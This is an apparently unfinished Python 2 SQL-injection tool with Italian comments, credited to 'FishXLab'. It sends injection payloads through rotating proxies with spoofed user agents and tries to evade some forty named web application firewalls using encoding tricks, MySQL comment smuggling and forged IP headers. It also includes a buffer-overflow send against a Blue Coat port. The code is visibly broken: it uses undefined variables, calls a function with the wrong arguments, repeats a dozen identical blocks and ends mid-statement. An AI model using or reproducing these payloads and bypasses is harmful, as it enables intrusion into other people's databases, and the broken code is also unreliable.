#!usr/bin/python
# -*- coding: utf-8 -*-
#TOOL CODED BY FishXLab


####################################################
##IMPORTO LIBRERIE
####################################################
try:
    from time import gmtime, strftime
    from random import choice
    from random import sample
    from urllib import urlencode
    import urlparse
    import urllib, sys, re, os, socket, httplib, urllib2, time, random
    import sre
    import string
    import getopt
    from base64 import decodestring, encodestring
    from os import path
    from re import search, findall
    from random import seed, randint
    from cookielib import LWPCookieJar
except ImportError:
    print """
Errore di Esecuzione:

  Sono richieste diverse librerie Python specifiche. 
  
  Questa Applicazione usa: time, urllib, urlparse, sys, re, os, socket, httplib, urllib2, random, sre, getopt, cookielib, base64

  Perfavore controlla se queste librerie sono state installate nel tuo python, sennò installale con il seguente comando:
  Linux:  sudo apt-get install {nome libreria}
  Windows:

"""
    sys.exit(1)

####################################################
##DEFINIZIONE USER AGENTS
####################################################
USER_AGENTS = [
	"Mozilla/4.0 (compatible; MSIE 6.0; Windows NT 5.1; SV1; Crazy Browser 1.0.5)",
	"curl/7.7.2 (powerpc-apple-darwin6.0) libcurl 7.7.2 (OpenSSL 0.9.6b)",
	"Mozilla/5.0 (X11; U; Linux amd64; en-US; rv:5.0) Gecko/20110619 Firefox/5.0",
    "Mozilla/4.0 (compatible; MSIE 8.0; Windows NT 6.1; WOW64; Trident/4.0; SLCC2; .NET CLR 2.0.50727; .NET CLR 3.5.30729; .NET CLR 3.0.30729; Media Center PC 6.0; InfoPath.2; OfficeLiveConnector.1.4; OfficeLivePatch.1.3; yie8)",
    "Opera/9.80 (Windows NT 5.1; U; cs) Presto/2.2.15 Version/10.10",
	"Mozilla/5.0 (Windows NT 6.1; Win64; x64; rv:2.0b8pre) Gecko/20101213 Firefox/4.0b8pre",
	"Mozilla/5.0 (compatible; MSIE 10.0; Windows NT 6.1; Trident/6.0)",
	"Mozilla/5.0 (compatible; MSIE 9.0; Windows NT 7.1; Trident/5.0)",
	"Mozilla/5.0 (compatible; MSIE 9.0; Windows NT 6.1; Trident/5.0) chromeframe/10.0.648.205",
    "Mozilla/5.0 (X11; U; Linux x86_64; en-US; rv:1.9.0.11) Gecko/2009061118 Fedora/3.0.11-1.fc9 Firefox/3.0.11",
    "Mozilla/5.0 (X11; U; Linux x86_64; en-US) AppleWebKit/532.0 (KHTML, like Gecko) Chrome/4.0.203.0 Safari/532.0",
    "Mozilla/5.0 (Macintosh; U; PPC Mac OS X Mach-O; en-US; rv:1.8.0.3) Gecko/20060427 Camino/1.0.1",
    "Mozilla/5.0 (Macintosh; U; Intel Mac OS X 10_6_2; en-US) AppleWebKit/534.16 (KHTML, like Gecko) Chrome/10.0.648.133 Safari/534.16",
    "Mozilla/5.0 (iPad; U; CPU iPhone OS 3_2 like Mac OS X; en-us) AppleWebKit/531.21.10 (KHTML, like Gecko) Version/4.0.4 Mobile/7B314",
    "Mozilla/5.0 (iPhone Simulator; U; CPU iPhone OS 3_2 like Mac OS X; en-us) AppleWebKit/531.21.10 (KHTML, like Gecko) Version/4.0.4 Mobile/7D11 Safari/531.21.10",
	"Mozilla/5.0 (compatible; MSIE 8.0; Windows NT 5.1; Trident/4.0; InfoPath.2; SLCC1; .NET CLR 3.0.4506.2152; .NET CLR 3.5.30729; .NET CLR 2.0.50727)",
	"Mozilla/5.0 (Macintosh; Intel Mac OS X 10_7_0) AppleWebKit/535.2 (KHTML, like Gecko) Chrome/15.0.861.0 Safari/535.2",
	"Mozilla/5.0 (Windows NT 5.1) AppleWebKit/535.2 (KHTML, like Gecko) Chrome/15.0.872.0 Safari/535.2",
	"Mozilla/5.0 (Windows NT 6.1) AppleWebKit/535.1 (KHTML, like Gecko) Chrome/14.0.812.0 Safari/535.1",
	"Mozilla/5.0 (compatible; Googlebot/2.1; +http://www.google.com/bot.html)",
	"Opera/9.80 (Windows NT 6.1; U; sv) Presto/2.7.62 Version/11.01",
	"Opera/9.80 (Windows NT 6.1; U; pl) Presto/2.7.62 Version/11.00",
	"Opera/9.80 (X11; Linux i686; U; pl) Presto/2.6.30 Version/10.61"
	]

####################################################
##DEFINIZIONE VARIABILI
####################################################
param = ""
googlesearch = False
arg_end = "#"
arg_eva = "+" 
colmax = 50
socket.setdefaulttimeout(10)
logfile = "MySQL-Injector.log"
tablefuzz = "tablesfuzz.txt"
columnfuzz = "columnsfuzz.txt"
loadfilefuzz = "loadfilefuzz.txt"
sessfile = "sesstb.txt"
metodo = "GET"
url = ""
proxy = "None"
arg_string = ""
arg_pmiht = ""
arg_umiht = ""
arg_tblind = "None"
arg_table = "None"
arg_database = "None"
arg_columns = "None"
arg_row = "Rows"
arg_cookie = "None"
arg_insert = "None"
arg_where = ""
arg_orderby = ""
arg_debug = "off"
arg_rowdisp = 1
arg_wordlist = ""
arg_ssl = "off"
arg_proxy_auth = ""
arg_error = "None"
arg_union = "None"
arg_boolean = "None"
arg_time = "None"
arg_waf = "None"
arg_inline = "None"
arg_stacked = "None"
MIHT = "concat(0x1e,0x1e,"
mode = "None"
lower_bound = 0
upper_bound = 16069
line_URL = ""
count_URL = ""
cur_db = ""
cur_table = ""
terminal = ""
count = 0
gets = 0
table_num = 0
num = 0
ser_ver = 3
version =[]
let_pos = 1
lim_num = 0
waf_bypass = "None"
agent = ""
agent = random.choice(USER_AGENTS)
conc = "CONCAT"
g_conc = "GROUP_CONCAT"
m_set = "MAKE_SET"
x=0
delimiter_start = "master italian"
delimiter_stop = "hackers team"
W  = "\033[0m";  
R  = "\033[1;31m"; 
G  = "\033[32m"; 
O  = "\033[1;33m"; 
B  = "\033[1;34m"; 
Y  = "\033[1;33m";

def RAND_NUM(NUM):
        for i in range(NUM):
            valuei = random()
            print(valuei)
    

######################################################
##FUNZIONE inviodati() PER RICHIEST HTTP GET/POST/PUT
######################################################
def inviodati(head_url,inj):
     global gets;global proxy_num
     if metodo == "get" or metodo == "GET" or metodo == "Get":
        source = ""
        inj = inj.replace("+",arg_eva)
        request_web = urllib2.Request(head_url+inj)
        request_web.add_header('User-Agent',agent)
        while len(source) < 1:
                geturl = head_url+inj
                if arg_debug == "on":
                        print "\n###############| [",gets,"] HTTP GET REQUEST [",gets,"] |###############"
                        print "[*] PROXY:",proxy_list_count[proxy_num % proxy_len]+"\n[*] USER-AGENT:",agent+"\n[*] URL:",geturl,"\n#########################################################\n"
                try:
                        gets+=1;proxy_num+=1
                        source = proxy_list[proxy_num % proxy_len].open(request_web).read()
                except (KeyboardInterrupt, SystemExit):
                        raise
                except (urllib2.HTTPError):
                        print "\n###############| [",gets,"] HTTP GET REQUEST [",gets,"] |###############"
                        print "[!] ERRORE INASPETTATO:", sys.exc_info()[0	],"\n[-] RIPROVA!"
                        print "[*] PROXY:",proxy_list_count[proxy_num % proxy_len]+"\n[*] USER-AGENT:",agent+"\n[*] URL:",geturl,"\n#########################################################\n"
                        break
                except:
                        print "[!] ERRORE INASPETTATO:", sys.exc_info()[0],"\n[-] CONTROLLA L'ERRORE E PROVA A RISOLVERLO!"
                        print "[*] PROXY:",proxy_list_count[proxy_num % proxy_len]+"\n[*] USER-AGENT:",agent+"\n[*] URL:",geturl,"\n#########################################################\n"
                        raise
        return source

     elif metodo == "post" or metodo == "POST" or metodo == "Post":
        source = ""
        inj = inj.replace("+",arg_eva)
        data = { 'username' : '%27' }
        encoder_data = urllib.urlencode(data)
        request_web = urllib2.Request(url,encoder_data)
        request_web.add_header('User-Agent',agent)
        while len(source) < 1:
                if arg_debug == "on":
                        print "\n###############| [",gets,"] HTTP POST REQUEST [",gets,"] |###############"
                        print "[*] PROXY:",proxy_list_count[proxy_num % proxy_len]+"\n[*] USER-AGENT:",agent+"\n[*] URL:",head_url,"\n[*] PARAMETRO:",param,"\n[*] VALUE:",inj,"\n###############################################################\n"
                try:
                        gets+=1;proxy_num+=1
                        source = proxy_list[proxy_num % proxy_len].open(request_web).read()
                except (KeyboardInterrupt, SystemExit):
                        raise
                except (urllib2.HTTPError):
                        print "[!] ERRORE INASPETTATO:", sys.exc_info()[0],"\n[-] RIPROVA!"
                        print "\n[*] PROXY:",proxy_list_count[proxy_num % proxy_len]+"\n[*] USER-AGENT:",agent+"\n[*] URL:",head_url,"\n[*] PARAMETRO:",param,"\n[*] VALUE:",inj,"\n###############################################################\n"
                        break
                except:
                        print "[!] ERRORE INASPETTATO:", sys.exc_info()[0],"\n[-] CONTROLLA L'ERRORE E PROVA A RISOLVERLO!"
                        print "[*] PROXY:",proxy_list_count[proxy_num % proxy_len]+"\n[*] USER-AGENT:",agent+"\n[*] URL:",head_url,"\n[*] PARAMETRO:",param,"\n[*] VALUE:",inj,"\n###############################################################\n"
                        raise
        return source

####################################################
##DEFINIZIONE PROCESSO COSTRUZIONE URL ALL'URL
####################################################
def GuessValue(head_url):
        lower = lower_bound;upper = upper_bound
        while lower < upper:
                try:
                        mid = (lower + upper) / 2
                        inj = inj + ">"+str(mid)
                        source = inviodati(head_url,inj)
                        match = re.findall(arg_string,source)
                        if len(match) >= 1:
                                lower = mid + 1
                        else:
                                upper = mid                    
                except (KeyboardInterrupt, SystemExit):
                        raise
                except:
                        pass

        if lower > lower_bound and lower < upper_bound:
                value = lower
        else:
                inj = inj + "="+str(lower)
                source = inviodati(head_url,inj)
                match = re.findall(arg_string,source)
                if len(match) >= 1:
                        value = lower
                else:
                        value = 63
                        sys.exit(1)
        return value



####################################################
##PROCESSO ESTRAZIONE COOKIES
####################################################

def configureCookieProcessor(cookiefile='/tmp/searchmyhash.cookie'):
	
	
	cookieHandler = LWPCookieJar()
	if cookieHandler is not None:
		if path.isfile (cookiefile):
			cookieHandler.load (cookiefile)
			
		opener = urllib2.build_opener ( urllib2.HTTPCookieProcessor(cookieHandler) )
		urllib2.install_opener (opener)

#################################################
## FUNZIONE IDENTIFICAZIONE E BYPASS WAF IPS IDS
#################################################
def waf_id_by(head_url,a):
          print "[#] Lista WAF, IPS, IDS:"
          print "[1] Airlock"
          print "[2] Anquanbao"
          print "[3] Blue Coat"
          print "[4] BlockDos"
          print "[5] BinarySec"
          print "[6] Bigip"
          print "[7] Barracuda"
          print "[8] CiscoAceXML"
          print "[9] CloudFlare"
          print "[10] DataPower"
          print "[11] Denyall"
          print "[12] DotDefender"
          print "[13] EdgeCast"
          print "[14] ExpressionEngine"
          print "[15] FortiWeb"
          print "[16] HyperGuard"
          print "[17] Incapsula"
          print "[18] ISAserver"
          print "[19] Jiasule"
          print "[20] Kona"
          print "[22] Knowsec"
          print "[23] Netcontinuum"
          print "[24] NewDefend"
          print "[25] Netscaler"
          print "[26] PaloAlto"
          print "[27] Profense"
          print "[28] Proventia"
          print "[29] Radware"
          print "[30] RequestValidationMode"
          print "[31] Senginx"
          print "[32] SecureIIS"
          print "[33] Safedog"
          print "[34] Teros"
          print "[35] Trafficshield"
          print "[36] Urlscan"
          print "[37] Uspses"
          print "[38] Varnish"
          print "[39] WebKnight"
          print "[40] WebAppSecure"
          ###################################################
          ## Bypass comuni e normali di tutti i filtri php/mysql
          ###################################################
          inj = ""
          volo = inviodati(head_url,inj)
         ###############################################################################################
          inj = "%252BAnD%252B%25271%2527%253D%25272%2527"
          taa = inviodati(head_url+inj)
          g = urllib.urlopen(taa)
          r = g.getcode()
          if r == 200 and volo != taa:
               print "[+] Bypass avvenuto con successo [+]"
               print "[!] Settaggio automatico: Double Encode URL [!]"
               def wafbyf(inj):
                  while inj != "None":
                    inj = urllib.urlencode(inj)
                    inj = urllib.urlencode(inj)
                  return inj
          else:
               print "[-] Bypass Double Encode URL Fallito [-]"
         ###############################################################################################
          inj = "and '1'='2'"
          inj = inj.encode("hex")
          inj = "unhex("+inj+")"
          tbb = inviodati(head_url+inj)
          gg = urllib.urlopen(tbb)
          rr = gg.getcode()
          if rr == 200 and volo != tbb:
               print "[+] Bypass avvenuto con successo [+]"
               print "[!] Settaggio automatico: Hex Encode URL [!]"
               def wafbyf(inj):
                  while inj != "None":
                    inj = inj.encode("hex")
                    inj = "unhex("+inj+")"
                  return inj
          else:
               print "[-] Bypass Hex Encode URL Fallito [-]"
         ###############################################################################################
          inj = ""
          tcc = inviodati(head_url+inj)
          ggg = urllib.urlopen(tcc)
          rrr = ggg.getcode()
          if rrr == 200 and volo != tcc:
               print "[+] Bypass avvenuto con successo [+]"
               print "[!] Settaggio automatico: Base64 Encode URL [!]"
               def wafbyf(inj):
                  while inj != "None":
                    inj = base64.b64encode(inj.encode(UNICODE_ENCODING))
                  return inj
          else:
               print "[-] Bypass Base64 Encode URL Fallito [-]"
         ###############################################################################################
          inj = "and %EF%BC%871%EF%BC%87=%EF%BC%872%EF%BC%87"
          tdd = inviodati(head_url+inj)
          gggg = urllib.urlopen(tdd)
          rrrr = gggg.getcode()
          if rrrr == 200 and volo != tdd:
               print "[+] Bypass avvenuto con successo [+]"
               print "[!] Settaggio automatico: Replace apostrophe with char UTF-8 [!]"
               def wafbyf(inj):
                  while inj != "None":
                     inj.replace("'","%EF%BC%87")
                  return inj
          else:
               print "[-] Bypass Replace apostrophe Fallito [-]"
         ###############################################################################################
          inj = ""
          tee = inviodati(head_url+inj)
          ggggg = urllib.urlopen(tee)
          rrrrr = ggggg.getcode()
          if rrrrr == 200 and volo != tee:
               print "[+] Bypass avvenuto con successo [+]"
               print "[!] Settaggio automatico: Double Char Encode URL [!]"
               def wafbyf(inj):
                  if inj != "None":
                    i = 0
                    while i < len(inj):
                         if inj[i] == '%' and (i < len(inj) - 2) and inj[i + 1:i + 2] in string.hexdigits and inj[i + 2:i + 3] in string.hexdigits:
                           inj += '%%25%s' % inj[i + 1:i + 3]
                           i += 3
                         else:
                           inj += '%%25%.2X' % ord(inj[i])
                           i += 1
                  return inj
          else:
               print "[-] Bypass Double Char Encode URL Fallito [-]"
          ###############################################################################################
          inj = "1 || 1 = 1 1 && 1 = 1"
          tff = inviodati(head_url+inj)
          gggggg = urllib.urlopen(tff)
          rrrrrr = gggggg.getcode()
          if rrrrrr == 200 and volo != tff:
             print "[+] Logical Symbol Bypass Identificato [+]"
             print "[+] Possibile che un firewall non filtri || e && al posto di OR e AND [+]"
             inj = "null' || 'a'=_binary'a"
             cara = inviodati(head_url,inj)
             ii = urllib.urlopen(kku)
             tvt = ii.getcode()
             if tvt == 200 and volo != cara:
               print "[+] Bypass avvenuto con successo [+]"
               print "[!] Settaggio automatico: Logical Symbol [!]"
               def wafbyf(inj):
                  while inj != "None":
                    inj.replace("AND" or "and", "&&")
                    inj.replace("OR" or "or", "||")
                    inj.replace("UNION" or "union", "||")
                  return inj
             else:
               print "[-] Bypass Logical Symbol Fallito [-]"
         ###############################################################################################
          inj = "UNIOUNIONN SELESELECTCT 2--"
          tgg = inviodati(head_url+inj)
          ggggggg = urllib.urlopen(tgg)
          rrrrrrr = ggggggg.getcode()
          if rrrrrrr == 200 and volo != tgg:
               print "[+] Bypass avvenuto con successo [+]"
               print "[!] Settaggio automatico: Sostizione NON Ricorsiva delle Keyword SQL [!]"
               def wafbyf(inj):
                  keywords = ("UNION", "SELECT", "INSERT", "UPDATE", "FROM", "WHERE")
                  if inj:
                    for keyword in keywords:
                       _ = random.randint(1, len(keyword) - 1)
                       inj = re.sub(r"(?i)\b%s\b" % keyword, "%s%s%s" % (keyword[:_], keyword, keyword[_:]), inj)
                  return inj
          else:
               print "[-] Bypass Sostituzione NON ricorsiva Fallito [-]"
         ###############################################################################################
          inj = "AND GREATEST(1,2+1)=1"
          thh = inviodati(head_url+inj)
          gggggggg = urllib.urlopen(thh)
          rrrrrrrr = gggggggg.getcode()
          if rrrrrrrr == 200 and volo != thh:
               print "[+] Bypass avvenuto con successo [+]"
               print "[!] Settaggio automatico: Greatest function replace [!]"
               def wafbyf(inj):
                  if inj:
                    match = re.search(r"(?i)(\b(AND|OR)\b\s+)(?!.*\b(AND|OR)\b)([^>]+?)\s*>\s*([^>#-]+)", inj)
                    if match:
                      _ = "%sGREATEST(%s,%s+1)=%s" % (match.group(1), match.group(4), match.group(5), match.group(4))
                      inj = inj.replace(match.group(0), _)
                  return inj
          else:
               print "[-] Bypass Greatest function replace Fallito [-]"
         ###############################################################################################
          inj = "%C0%AAAND%C0%AA1%C0%BF2"
          tii = inviodati(head_url+inj)
          ggggggggg = urllib.urlopen(tii)
          rrrrrrrrr = ggggggggg.getcode()
          if hht == 200 and volo != kkh:
               print "[+] Bypass avvenuto con successo [+]"
               print "[!] Settaggio automatico: Over Long UTF-8 Encode URL [!]"
               def wafbyf(inj):
                  if inj:
                    i = 0
                    while i < len(inj):
                       if inj[i] == '%' and (i < len(inj) - 2) and inj[i + 1:i + 2] in string.hexdigits and inj[i + 2:i + 3] in string.hexdigits:
                         retVal += payload[i:i + 3]
                         i += 3
                       else:
                         if inj[i] not in (string.ascii_letters + string.digits):
                           inj += "%%C0%%%.2X" % (0x8A | ord(inj[i]))
                         else:
                           inj += inj[i]
                           i += 1
                  return inj
          else:
               print "[-] BypassOver Long UTF-8 Encode URL Fallito [-]"

         ###############################################################################################
          inj = "IF(ISNULL(1),2=1,1=2)+AND+'1'='2'"
          kkh = inviodati(head_url+inj)
          uuu = urllib.urlopen(kku)
          hht = uuu.getcode()
          if hht == 200 and volo != kkh:
               print "[+] Bypass avvenuto con successo [+]"
               print "[!] Settaggio automatico: IFNULL(ISNULL()) replace [!]"
               def wafbyf(inj):
                      if inj and inj.find("IFNULL") > -1:
                         while inj.find("IFNULL(") > -1:
                            index = inj.find("IFNULL(")
                            depth = 1
                            comma, end = None, None
                            for i in xrange(index + len("IFNULL("), len(inj)):
                               if depth == 1 and inj[i] == ',':
                                  comma = i
                               elif depth == 1 and inj[i] == ')':
                                  end = i
                                  break
                               elif inj[i] == '(':
                                  depth += 1
                               elif inj[i] == ')':
                                  depth -= 1

                            if comma and end:
                               _ = inj[index + len("IFNULL("):comma]
                               __ = inj[comma + 1:end].lstrip()
                               newVal = "IF(ISNULL(%s),%s,%s)" % (_, __, _)
                               inj = inj[:index] + newVal + inj[end + 1:]
                            else:
                               break

                      return inj
          else:
               print "[-] BypassOver IFNULL(ISNULL()) replace [-]"





          ###################################################
          ## Bypass Firewall SPecifici
          ###################################################
          ##  MODSECURITY
          inj = "%20and%20%271%27%3D%272%27"
          p_ki = inviodati(head_url+inj)
          if "ModSecurity" in p_ki or "Mod_Security" in p_ki or "This error was generated by Mod_Security" in p_ki or "Mod Security":
            mn = head_url+inj
            umsn = urllib.urlopen(mn)
            codicex = uuu.getcode()
            print "[!] ModSecurity  IDENTIFICATO [!]"
            print "[*] Caricamento Bypass....... [*]"
            ##VERSIONE NORMALE
            inj = arg_eva+"/*!AND '1'='2'*/"
            modsecuritynormale = inviodati(head_url,inj)
            print "[#] Mod Security Bypass SQL filter Attack con /*!query*/ [#]"
            if modsecuritynormale != p_ki and codicex == 200: 
                print "[+] BYPASS AVVENUTO CON SUCCESSO [+]"
                print "[!] Settaggio automatico del bypass nei payload [!]"
                def wafbyf(inj):
                   if inj:
                     postfix = ''
                     for comment in ('#', '--', '/*'):
                        if comment in inj:
                          postfix = inj[inj.find(comment):]
                          inj = inj[:inj.find(comment)]
                          break
                     if ' ' in inj:
                       inj = "%s /*!%s*/%s" % (inj[:inj.find(' ')], inj[inj.find(' ') + 1:], postfix)
                   return inj
                sys.exit(1)
            else:
                print "[-] Bypass Fallito [-]"
                print "--------------------------------------------------------------------------------------------------"
                ##VERSIONE N           
                inj = "/*!30574AND '1'='2'*/"
                modsecurityN = inviodati(head_url,inj)
                mn = head_url+inj
                umsn = urllib.urlopen(mn)
                codicex = uuu.getcode()
                print "[#] Mod Security Bypass SQL filter Attack con /*!30,[n*3],query*/ [#]"
                if modsecurityN != p_ki and codicex == 200: 
                  print "[+] BYPASS AVVENUTO CON SUCCESSO [+]"
                  print "[!] Settaggio automatico del bypass nei payload [!]"
                  def wafbyf(inj):
                   if payload:
                     postfix = ''
                     for comment in ('#', '--', '/*'):
                        if comment in inj:
                          postfix = inj[inj.find(comment):]
                          inj = inj[:inj.find(comment)]
                          break
                     if ' ' in inj:
                       inj = "%s /*!30435%s*/%s" % (inj[:inj.find(' ')], inj[inj.find(' ') + 1:], postfix)
                   return retVal
                  sys.exit(1)
                else:
                  print "[-] Bypass Fallito [-]"
                  print "--------------------------------------------------------------------------------------------------"
                  ##VERSIONE ZERO
                  inj = "/*!00000AND '1'='2'*/"
                  modsecurityzero = inviodati(head_url,inj)
                  mn = head_url+inj
                  umsn = urllib.urlopen(mn)
                  codicex = uuu.getcode()
                  print "[#] Mod Security Bypass SQL filter Attack con /*!00000query*/ [#]"
                  if modsecurityzero != p_ki and codicex == 200: 
                    print "[+] BYPASS AVVENUTO CON SUCCESSO [+]"
                    print "[!] Settaggio automatico del bypass nei payload [!]"
                    def wafbyf(inj):
                     if inj:
                      postfix = ''
                      for comment in ('#', '--', '/*'):
                        if comment in inj:
                          postfix = inj[inj.find(comment):]
                          inj = inj[:inj.find(comment)]
                          break
                     if ' ' in inj:
                       inj = "%s /*!00000%s*/%s" % (inj[:inj.find(' ')], inj[inj.find(' ') + 1:], postfix)
                     return retVal
                    sys.exit(1)
                  else:
                    print "[-] Bypass Fallito [-]"
                    print "--------------------------------------------------------------------------------------------------"
          ###################
          ##  VARNISH
          elif "Varnish" in p_ki or "Varnish Firewall" in p_ki or "Varnish cache server" in p_ki or "Too Many Request - Varnish stopped" in p_ki: 
            mn = head_url+inj
            umsn = urllib.urlopen(mn)
            codicex = uuu.getcode()
            print "[!] Varnish Firewall  IDENTIFICATO [!]"
            print "[#] Varnish Fake HTTP Header X-forwarded-for attack [#]"
            print "[*] Inizio Bypass....... [*]"
            def randomIP():
               numbers = []
               while not numbers or numbers[0] in (10, 172, 192):
                  numbers = sample(xrange(1, 255), 4)
               return '.'.join(str(_) for _ in numbers)
            print "[+] Creazione Falso IP:",randomIP()
            print "[*] Modificazione X-forwarded-for con falso IP... [*]"
            request_web.add_header('X-forwarded-for',randomIP())
            inj = "%20and%20%271%27%3D%272%27"
            varnish = inviodati(head_url,inj)
            if varnish != p_ki:
               print "[+] BYPASS AVVENUTO CON SUCCESSO [+]"
               print "[!] Settaggio automatico del bypass nei payload [!]"
               def wafbyf():
                   request_web.add_header('X-forwarded-for',randomIP())
               fal_v = "off"
            else:
               print "[-] Bypass Fallito [-]"
               fal_v = "on"
            if fal_v == "on":
              print "[#] Varnish Fake HTTP header X-originating-IP attack [#]"
              print "[*] Inizio Bypass....... [*]"
              request_web.add_header('X-forwarded-for',"127.0.0.1")
              request_web.add_header('X-remote-IP',"127.0.0.1")
              request_web.add_header('X-originating-IP',"127.0.0.1")
              request_web.add_header('X-remote-add',"127.0.0.1")
              inj = "%20and%20%271%27%3D%272%27"
              varnish = inviodati(head_url,inj)
              if varnish != p_ki:
                print "[+] BYPASS AVVENUTO CON SUCCESSO [+]"
                print "[!] Settaggio automatico del bypass nei payload [!]"
              else:
                print "[-] Bypass Fallito [-]"
                print "--------------------------------------------------------------------------------------------------"
                sys.exit(1)

          ###################
          ##  BLUE COAT
          elif "Blue Coat" in p_ki or "Blue Coat Web Filter" in p_ki or "blue coat" in p_ki : 
            print "[!] Blue Coat Firewall  IDENTIFICATO [!]"
            print "[#] Blue Coat SQL Bypass filter Attack [#]"
            print "[*] Inizio Bypass....... [*]"
            inj = "AND%09'b'='a' LIKE 1"
            bluecoat = inviodati(head_url,inj)
            if bluecoat != p_ki and codicex == 200: 
               print "[+] BYPASS AVVENUTO CON SUCCESSO [+]"
               print "[!] Settaggio automatico del bypass nei payload [!]"
               def kijn(inj):
                  while inj != "None":
                       inj = inj.replace(" ","%09")
                  return inj
               fal_b = "off"
            else:
               print "[-] Bypass Fallito [-]"
               fal_b = "on"
               if fal_b == "on":
                  print "[#] Blue Coat Buffer Overflow Code Execution Attack [#]"
                  print "[*] Inizio Bypass....... [*]"
                  host=ip
                  port=16102
                  buffer = 'Aa0Aa1Aa2Aa3Aa4Aa5Aa6Aa7Aa8Aa9Ab0Ab1Ab2Ab3Ab4Ab5Ab6Ab7Ab8Ab9Ac0Ac1Ac2Ac3Ac4Ac5Ac6Ac7Ac8Ac9Ad0Ad1Ad2Ad3Ad4Ad5Ad6Ad7Ad8Ad9Ae0Ae1Ae2Ae3Ae4Ae5Ae6Ae7Ae8Ae9Af0Af1Af2Af3Af4Af5Af6Af7Af8Af9Ag0Ag1Ag2Ag3Ag4Ag5Ag6Ag7Ag8Ag9Ah0Ah1Ah2Ah3Ah4Ah5Ah6Ah7Ah8Ah9Ai0Ai1Ai2Ai3Ai4Ai5Ai6Ai7Ai8Ai9Aj0Aj1Aj2Aj3Aj4Aj5Aj6Aj7Aj8Aj9Ak0Ak1Ak2Ak3Ak4Ak5Ak6Ak7Ak8Ak9Al0Al1Al2Al3Al4Al5Al6Al7Al8Al9Am0Am1Am2Am3Am4Am5Am6Am7Am8Am9An0An1An2An3An4An5An6An7An8An9Ao0Ao1Ao2Ao3Ao4Ao5Ao6Ao7Ao8Ao9Ap0Ap1Ap2Ap3Ap4Ap5Ap6Ap7Ap8Ap9Aq0Aq1Aq2Aq3Aq4Aq5Aq6Aq7Aq8Aq9Ar0Ar1Ar2Ar3Ar4Ar5Ar6Ar7Ar8Ar9As0As1As2As3As4As5As6As7As8As9At0At1At2At3At4At5At6At7At8At9Au0Au1Au2Au3Au4Au5Au6Au7Au8Au9Av0Av1Av2Av3Av4Av5Av6Av7Av8Av9Aw0Aw1Aw2Aw3Aw4Aw5Aw6Aw7Aw8Aw9Ax0Ax1Ax2Ax3Ax4Ax5Ax6Ax7Ax8Ax9Ay0Ay1Ay2Ay3Ay4Ay5Ay6Ay7Ay8Ay9Az0Az1Az2Az3Az4Az5Az6Az7Az8Az9Ba0Ba1Ba2Ba3Ba4Ba5Ba6Ba7Ba8Ba9Bb0Bb1Bb2Bb3Bb4Bb5Bb6Bb7Bb8Bb9Bc0Bc1Bc2Bc3Bc4Bc5Bc6Bc7Bc8Bc9Bd0Bd1Bd2Bd3Bd4Bd5Bd6Bd7Bd8Bd9Be0Be1Be2Be3Be4Be5Be6Be7Be8Be9Bf0Bf1Bf2Bf3Bf4Bf5Bf6Bf7Bf8Bf9Bg0Bg1Bg2Bg3Bg4Bg5Bg6Bg7Bg8Bg9Bh0Bh1Bh2Bh3Bh4Bh5Bh6Bh7Bh8Bh9Bi0Bi1Bi2Bi3Bi4Bi5Bi6Bi7Bi8Bi9Bj0Bj1Bj2Bj3Bj4Bj5Bj6Bj7Bj8Bj9Bk0Bk1Bk2Bk3Bk4Bk5Bk6Bk7Bk8Bk9Bl0Bl1Bl2Bl3Bl4Bl5Bl6Bl7Bl8Bl9Bm0Bm1Bm2Bm3Bm4Bm5Bm6Bm7Bm8Bm9Bn0Bn1Bn2Bn3Bn4Bn5Bn6Bn7Bn8Bn9'
                  #1068 overwites ECX
                  #1080 overwrites EIP  
                  s=socket.socket(socket.AF_INET, socket.SOCK_STREAM) 
                  connect=s.connect((host,port)) 
                  s.send(buffer) 
                  time.sleep(1)
                  s.close() 
                  print "[+] BYPASS AVVENUTO CON SUCCESSO [+]"
                  print "[!] Settaggio automatico del bypass nei payload [!]"

          print "--------------------------------------------------------------------------------------------------"
          if "ModSecurity" in p_ki: 
            print "[!] ModSecurity  IDENTIFICATO [!]"
            print "[*] Inizio Bypass....... [*]"
            print "--------------------------------------------------------------------------------------------------"
          if "ModSecurity" in p_ki: 
            print "[!] ModSecurity  IDENTIFICATO [!]"
            print "[*] Inizio Bypass....... [*]"
            print "--------------------------------------------------------------------------------------------------"
          if "ModSecurity" in p_ki: 
            print "[!] ModSecurity  IDENTIFICATO [!]"
            print "[*] Inizio Bypass....... [*]"
            print "--------------------------------------------------------------------------------------------------"
          if "ModSecurity" in p_ki: 
            print "[!] ModSecurity  IDENTIFICATO [!]"
            print "[*] Inizio Bypass....... [*]"
            print "--------------------------------------------------------------------------------------------------"
          if "ModSecurity" in p_ki: 
            print "[!] ModSecurity  IDENTIFICATO [!]"
            print "[*] Inizio Bypass....... [*]"
            print "--------------------------------------------------------------------------------------------------"
          if "ModSecurity" in p_ki: 
            print "[!] ModSecurity  IDENTIFICATO [!]"
            print "[*] Inizio Bypass....... [*]"
            print "--------------------------------------------------------------------------------------------------"
          if "ModSecurity" in p_ki: 
            print "[!] ModSecurity  IDENTIFICATO [!]"
            print "[*] Inizio Bypass....... [*]"
            print "--------------------------------------------------------------------------------------------------"
          if "ModSecurity" in p_ki: 
            print "[!] ModSecurity  IDENTIFICATO [!]"
            print "[*] Inizio Bypass....... [*]"
            print "--------------------------------------------------------------------------------------------------"
          if "ModSecurity" in p_ki: 
            print "[!] ModSecurity  IDENTIFICATO [!]"
            print "[*] Inizio Bypass....... [*]"
            print "--------------------------------------------------------------------------------------------------"
          if "ModSecurity" in p_ki: 
            print "[!] ModSecurity  IDENTIFICATO [!]"
            print "[*] Inizio Bypass....... [*]"
            print "--------------------------------------------------------------------------------------------------"
          if "ModSecurity" in p_ki: 
            print "[!] ModSecurity  IDENTIFICATO [!]"
            print "[*] Inizio Bypass....... [*]"
            print "--------------------------------------------------------------------------------------------------"
          if "ModSecurity" in p_ki: 
            print "[!] ModSecurity  IDENTIFICATO [!]"
            print "[*] Inizio Bypass....... [*]"
            print "--------------------------------------------------------------------------------------------------"
          if "ModSecurity" in p_ki: 
            print "[!] ModSecurity  IDENTIFICATO [!]"
            print "[*] Inizio Bypass....... [*]"
            print "--------------------------------------------------------------------------------------------------"
          if "ModSecurity" in p_ki: 
            print "[!] ModSecurity  IDENTIFICATO [!]"
            print "[*] Inizio Bypass....... [*]"
            print "--------------------------------------------------------------------------------------------------"
          if "ModSecurity" in p_ki: 
            print "[!] ModSecurity  IDENTIFICATO [!]"
            print "[*] Inizio Bypass....... [*]"
            print "--------------------------------------------------------------------------------------------------"
          if "ModSecurity" in p_ki: 
